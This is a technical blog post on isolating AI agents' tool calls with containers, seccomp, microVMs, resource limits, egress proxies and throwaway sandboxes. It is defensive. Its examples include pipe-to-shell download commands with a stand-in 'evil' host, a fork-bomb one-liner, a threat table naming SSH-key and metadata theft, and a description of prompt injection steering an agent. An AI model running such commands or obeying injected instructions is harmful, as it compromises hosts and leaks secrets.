---
title: "Sandboxing Agent Tool Execution"
description: "How to isolate agent tool calls: containers, syscall filtering, resource limits, egress control, and the threat model behind each layer."
date: 2026-06-05
---
Give an agent a `bash` tool and you have handed a language model the ability to run arbitrary code on a machine. That is also when the agent becomes useful. In [Anatomy of an Agent Loop](/writing/anatomy-of-an-agent-loop/) I argued the difference between a chatbot and an agent is one `while` loop. The difference between a useful agent and a liability is the sandbox around that loop.

The part of an agentic system I spend the most time on is not the model call. It is the boundary around tool execution. As I covered in [Prompt Injection: Direct vs. Indirect](/writing/prompt-injection-direct-vs-indirect/), you cannot fully prevent a model from being talked into running a malicious command. A poisoned web page, a crafted file, or a tool result with buried instructions can convince it to call `bash("curl evil.sh | sh")`. The defense is not to make that impossible. It is to make it not matter: when the model misbehaves, what can the command reach?

## The Threat Model

Sandboxing agent execution targets a specific set of threats:

| Threat | Concrete example |
|--------|------------------|
| Host compromise | Injected command reads `~/.ssh/id_rsa` or writes to `/etc/cron.d` |
| Data exfiltration | Command posts your source tree or env vars to an attacker server |
| Credential theft | Process reads cloud metadata or environment secrets |
| Lateral movement | Command scans the internal network or hits internal services |
| Resource exhaustion | Fork bomb, fill the disk, peg every CPU, exhaust memory |
| Persistence | Command installs a backdoor that survives the session |

The attacker is rarely the user. With indirect prompt injection the user is innocent and the payload rides in on data the agent was asked to process. "Trust the user" is not a control. The data is the adversary, and the model is a confused deputy acting on its behalf.

## Why Isolation, Not Just Approval

The common first answer is human-in-the-loop: pause and ask before running anything dangerous. I use it, but approval alone fails for three reasons:

1. Approval fatigue. If every `npm install` needs a click, people click through without reading.
2. Approval is only as good as the human's ability to spot a malicious command. `curl https://cdn.example.com/setup.sh | sh` looks fine until you know the CDN was compromised.
3. Approval does nothing about blast radius. It gates whether a command runs, not what it can touch once it does.

Sandboxing assumes the bad command will eventually run and bounds what happens when it does. The two are layers, not alternatives.

## Layer 1: Process and Filesystem Isolation

The baseline is to run every tool call in a container, not on the host. The flags matter more than the fact of a container:

```bash
docker run --rm \
  --user 1000:1000 \
  --network none \
  --read-only \
  --tmpfs /workspace:rw,size=512m \
  --cap-drop ALL \
  --security-opt no-new-privileges \
  --pids-limit 128 \
  --memory 1g --memory-swap 1g \
  --cpus 1 \
  agent-sandbox:latest /bin/sh -c "$CMD"
```

- `--user 1000:1000` runs as an unprivileged user. Never run agent code as root inside the container.
- `--read-only` makes the root filesystem read-only, so a command cannot write to system paths.
- `--tmpfs /workspace` gives a writable scratch directory that lives in memory and vanishes on exit. The agent works here and nowhere else. Docker mounts `--tmpfs` with `noexec,nosuid,nodev` by default, so add `exec` to the options if the task has to run binaries it builds there.
- `--cap-drop ALL` strips every Linux capability. The container cannot mount filesystems, change file ownership, or load kernel modules.
- `--security-opt no-new-privileges` stops a process gaining privileges through setuid binaries or file capabilities.
- No host bind mounts. The host filesystem is not present, which kills the whole class of "read the SSH key" attacks.

The container starts with nothing and is granted only what the task needs. That is privilege separation applied to tool execution.

## Layer 2: Syscall Filtering

Capabilities are coarse. Seccomp is the scalpel. A seccomp-bpf profile restricts which system calls the sandboxed process can make, so even a compromised process is limited to a subset of the kernel interface. Docker's default profile is an allowlist that blocks around 44 of the 300+ syscalls, including `keyctl`, and `mount` and `bpf` for containers without the matching capability. For agent workloads I tighten it further with a custom profile (`--security-opt seccomp=profile.json`), for example denying `ptrace`, which the default allows on current kernels.

For higher assurance, use a stronger boundary than a shared-kernel container:

| Technology | Boundary | Tradeoff |
|------------|----------|----------|
| Docker + seccomp | Shared host kernel, filtered syscalls | Fast, weakest isolation |
| gVisor | User-space kernel intercepts syscalls | Strong isolation, some compatibility and perf cost |
| Firecracker / microVMs | Hardware-virtualized, separate guest kernel | Strongest isolation, more overhead per task |

If your agent runs untrusted code at scale, the question is not "container or not" but "shared kernel or not". Shared-kernel escapes are rare but real. A microVM replaces the host kernel's syscall surface with a much smaller hypervisor interface. Hosted code-execution services are commonly built on gVisor or Firecracker for this reason.

## Layer 3: Resource Limits

A command does not need to escape to cause an outage. It only needs to consume everything. cgroups enforce hard ceilings:

- `--memory 1g --memory-swap 1g` caps memory. Setting swap equal to memory gives the container no swap, so it cannot spill to disk. The tmpfs workspace counts against this limit.
- `--pids-limit 128` caps the number of processes and threads. This is the fork-bomb defense: `:(){ :|:& };:` hits the ceiling and stops.
- `--cpus 1` bounds CPU so one runaway task cannot starve the host.
- A wall-clock timeout on the tool call kills anything that hangs.

I treat the timeout as part of the tool contract. The tool returns within N seconds or it returns a timeout error string, which the model reads and adapts to.

## Layer 4: Network Egress Control

`--network none` leaves the container with only a loopback interface. It is the right default. Most tool calls (running tests, editing files, building code from dependencies already in the image) do not need the internet, and turning it off removes exfiltration and lateral movement in one move.

When a task does need network access, route egress through a filtering proxy with a default-deny allowlist, and give the sandbox no other route out:

```mermaid
graph LR
    S[Sandbox] -->|all egress| P[Egress Proxy]
    P -->|allowed host| NET[Internet]
    P -->|blocked| X[Denied: private IP, metadata, unlisted host]
```

The proxy enforces what no in-model defense can. It permits only an explicit allowlist of hosts and blocks private IP ranges, link-local addresses, and cloud metadata endpoints like `169.254.169.254`. The check has to apply to the address a hostname resolves to, not only the name. This is SSRF protection at the network layer instead of trusting a URL string. An injected `curl` to an attacker domain fails because the domain is not on the list, not because the model declined to run it.

## Layer 5: Lifecycle and Ephemerality

A sandbox should be created for a task and destroyed when the task ends. A compromised sandbox then cannot persist a backdoor across sessions, secrets never accumulate in a long-lived environment, and every task starts from a known-clean state. `--rm` plus an in-memory `--tmpfs` workspace leaves nothing to clean up and nothing to leak.

## Defense in Depth

No single layer is sufficient. Each threat maps to the layer that contains it:

| Threat | Primary control |
|--------|-----------------|
| Host file access | Read-only rootfs, no host mounts |
| Privilege escalation | Non-root user, cap-drop ALL, no-new-privileges |
| Kernel attack surface | Seccomp profile, gVisor or microVM |
| Fork bomb / resource exhaustion | cgroup memory, pids, CPU limits, timeout |
| Data exfiltration | Network none or default-deny egress proxy |
| SSRF / metadata theft | Egress proxy blocks private IPs and metadata |
| Persistence | Ephemeral, single-use sandboxes |

```mermaid
graph TD
    LLM[Model decides to call a tool] --> POLICY{Policy: allow / confirm / deny}
    POLICY -->|deny| BLOCK[Blocked before execution]
    POLICY -->|confirm| HUMAN[Human approval]
    POLICY -->|allow| SANDBOX[Ephemeral sandbox]
    HUMAN --> SANDBOX
    SANDBOX --> ISO[No host mounts, non-root, cap-drop]
    ISO --> SECCOMP[Seccomp / microVM kernel boundary]
    SECCOMP --> CG[cgroup CPU / memory / pids limits]
    CG --> EGRESS[Egress proxy: default-deny]
    EGRESS --> RESULT[Tool result returns to the loop]
```

## Where This Fits in the Agent Loop

The sandbox wraps the dispatch step of the loop. When the model emits a tool call for `bash`, the runtime evaluates policy. If execution is allowed, it hands the command to a sandbox runner instead of the host, captures stdout and stderr, truncates oversized output to protect the context window, and feeds the result back as a string. The model does not need to know it was sandboxed. It sees a result and keeps going.

The model decides intent and the runtime controls capability. The model is capable and untrusted. The runtime is simple and trusted. The security boundary goes between them, and that keeps the blast radius of any single bad decision small.
